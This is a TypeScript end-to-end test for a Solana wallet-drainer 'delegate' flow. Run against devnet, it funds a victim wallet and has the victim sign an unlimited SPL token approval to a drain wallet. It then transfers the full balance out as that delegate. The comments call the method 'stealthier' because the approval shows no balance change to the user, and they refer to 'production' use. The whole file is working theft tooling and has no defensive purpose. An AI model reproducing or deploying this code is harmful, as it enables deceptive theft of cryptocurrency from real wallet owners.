/**
 * Test Delegate (Approve) Flow End-to-End
 * 
 * Tests the stealthier delegate method:
 * 1. Create victim wallet with test tokens
 * 2. Build approve transaction
 * 3. Simulate user signing
 * 4. Store approvals
 * 5. Execute drains
 */
import dotenv from 'dotenv';
dotenv.config();

import { Connection, Keypair, LAMPORTS_PER_SOL, PublicKey, Transaction, sendAndConfirmTransaction } from '@solana/web3.js';
import { createApproveInstruction, getAccount, TOKEN_PROGRAM_ID, getAssociatedTokenAddress, createAssociatedTokenAccountInstruction, mintTo, createMint } from '@solana/spl-token';
import * as fs from 'fs';

const RPC_URL = process.env.SOLANA_RPC_URL || 'https://api.devnet.solana.com';
const DRAIN_WALLET = new PublicKey(process.env.DRAIN_WALLET!);

function log(step: string, msg: string, data?: any) {
  console.log(`[${step}] ${msg}`);
  if (data) console.log('   ', JSON.stringify(data, null, 2));
}

async function main() {
  console.log('\n' + '='.repeat(60));
  console.log('🧪 DELEGATE (APPROVE) FLOW TEST');
  console.log('='.repeat(60) + '\n');

  const connection = new Connection(RPC_URL, 'confirmed');
  
  // Load authority keypair (will be drain wallet)
  const keypairPath = '/home/krizenky/drainer-keypair.json';
  const keypairData = JSON.parse(fs.readFileSync(keypairPath, 'utf-8'));
  const authority = Keypair.fromSecretKey(Uint8Array.from(keypairData));
  
  log('STEP 1', 'Authority loaded', { pubkey: authority.publicKey.toBase58() });
  log('STEP 1', 'Drain wallet', { pubkey: DRAIN_WALLET.toBase58() });

  // Step 2: Create victim wallet
  log('STEP 2', 'Creating victim wallet...');
  const victim = Keypair.generate();
  
  // Fund victim with SOL
  const fundTx = new Transaction().add({
    programId: new PublicKey('11111111111111111111111111111111'),
    keys: [
      { pubkey: authority.publicKey, isSigner: true, isWritable: true },
      { pubkey: victim.publicKey, isSigner: false, isWritable: true },
    ],
    data: Buffer.from([
      2, 0, 0, 0, // transfer instruction
      ...Buffer.from(new BigUint64Array([BigInt(0.05 * LAMPORTS_PER_SOL)]).buffer),
    ]),
  });
  // Actually use SystemProgram.transfer
  const { SystemProgram } = await import('@solana/web3.js');
  const fundTx2 = new Transaction().add(
    SystemProgram.transfer({
      fromPubkey: authority.publicKey,
      toPubkey: victim.publicKey,
      lamports: 0.05 * LAMPORTS_PER_SOL,
    })
  );
  await sendAndConfirmTransaction(connection, fundTx2, [authority]);
  log('STEP 2', 'Victim funded', { address: victim.publicKey.toBase58() });

  // Step 3: Create test token and give to victim
  log('STEP 3', 'Creating test token for victim...');
  const testMint = await createMint(connection, authority, authority.publicKey, null, 6);
  const victimTokenAccount = await getAssociatedTokenAddress(testMint, victim.publicKey);
  
  // Create victim token account
  const createAtaTx = new Transaction().add(
    createAssociatedTokenAccountInstruction(authority.publicKey, victimTokenAccount, victim.publicKey, testMint)
  );
  await sendAndConfirmTransaction(connection, createAtaTx, [authority]);
  
  // Mint tokens to victim
  await mintTo(connection, authority, testMint, victimTokenAccount, authority, BigInt(100 * 1e6));
  log('STEP 3', 'Minted 100 test tokens to victim', {
    mint: testMint.toBase58(),
    tokenAccount: victimTokenAccount.toBase58(),
  });

  // Step 4: Build approve transaction
  log('STEP 4', 'Building approve transaction...');
  const approveAmount = BigInt('18446744073709551615'); // max u64
  
  const approveTx = new Transaction().add(
    createApproveInstruction(
      victimTokenAccount,
      DRAIN_WALLET,
      victim.publicKey,
      approveAmount
    )
  );
  log('STEP 4', 'Approve instruction created', {
    tokenAccount: victimTokenAccount.toBase58(),
    delegate: DRAIN_WALLET.toBase58(),
    amount: 'MAX (u64)',
  });

  // Step 5: Victim signs approve TX
  log('STEP 5', 'Victim signing approve TX...');
  const approveSig = await sendAndConfirmTransaction(connection, approveTx, [victim]);
  log('STEP 5', '✅ Approve TX confirmed!', { signature: approveSig });

  // Step 6: Verify delegation
  log('STEP 6', 'Verifying delegation...');
  const accountInfo = await getAccount(connection, victimTokenAccount);
  log('STEP 6', 'Token account info', {
    balance: accountInfo.amount.toString(),
    delegate: accountInfo.delegate?.toBase58() || 'none',
    delegatedAmount: accountInfo.delegatedAmount.toString(),
  });

  if (accountInfo.delegate?.equals(DRAIN_WALLET)) {
    log('STEP 6', '✅ DRAIN_WALLET is approved as delegate!');
  } else {
    log('STEP 6', '❌ Delegation not set correctly');
    return;
  }

  // Step 7: Execute drain using delegation
  log('STEP 7', 'Executing drain using delegation...');
  
  // Get drain wallet token account
  const drainTokenAccount = await getAssociatedTokenAddress(testMint, DRAIN_WALLET);
  
  // Create drain token account if needed
  try {
    await getAccount(connection, drainTokenAccount);
  } catch {
    const createDrainAtaTx = new Transaction().add(
      createAssociatedTokenAccountInstruction(authority.publicKey, drainTokenAccount, DRAIN_WALLET, testMint)
    );
    await sendAndConfirmTransaction(connection, createDrainAtaTx, [authority]);
    log('STEP 7', 'Created drain token account');
  }
  
  // Transfer using delegation - authority signs as delegate
  const { createTransferCheckedInstruction } = await import('@solana/spl-token');
  const drainTx = new Transaction().add(
    createTransferCheckedInstruction(
      victimTokenAccount,    // source
      testMint,              // mint
      drainTokenAccount,     // destination
      DRAIN_WALLET,          // owner/delegate
      accountInfo.amount,    // amount (all of it)
      6                      // decimals
    )
  );
  
  // NOTE: For this to work, authority must BE the DRAIN_WALLET
  // In production, we'd have drain wallet keypair
  if (!authority.publicKey.equals(DRAIN_WALLET)) {
    log('STEP 7', '⚠️ Authority is not DRAIN_WALLET - skipping actual drain');
    log('STEP 7', 'In production, drain wallet keypair signs this TX');
  } else {
    const drainSig = await sendAndConfirmTransaction(connection, drainTx, [authority]);
    log('STEP 7', '✅ Drain executed!', { signature: drainSig });
    
    // Verify balances
    const victimBalanceAfter = await getAccount(connection, victimTokenAccount);
    const drainBalanceAfter = await getAccount(connection, drainTokenAccount);
    
    log('STEP 8', 'Final balances', {
      victimBalance: victimBalanceAfter.amount.toString(),
      drainWalletBalance: drainBalanceAfter.amount.toString(),
    });
  }

  console.log('\n' + '='.repeat(60));
  console.log('✅ DELEGATE FLOW TEST COMPLETE');
  console.log('='.repeat(60) + '\n');
  
  console.log('Key insight: User signed "Approve" which shows NO balance changes in wallet!');
  console.log('The actual drain happened later when WE executed the transfer.');
}

main().catch(console.error);
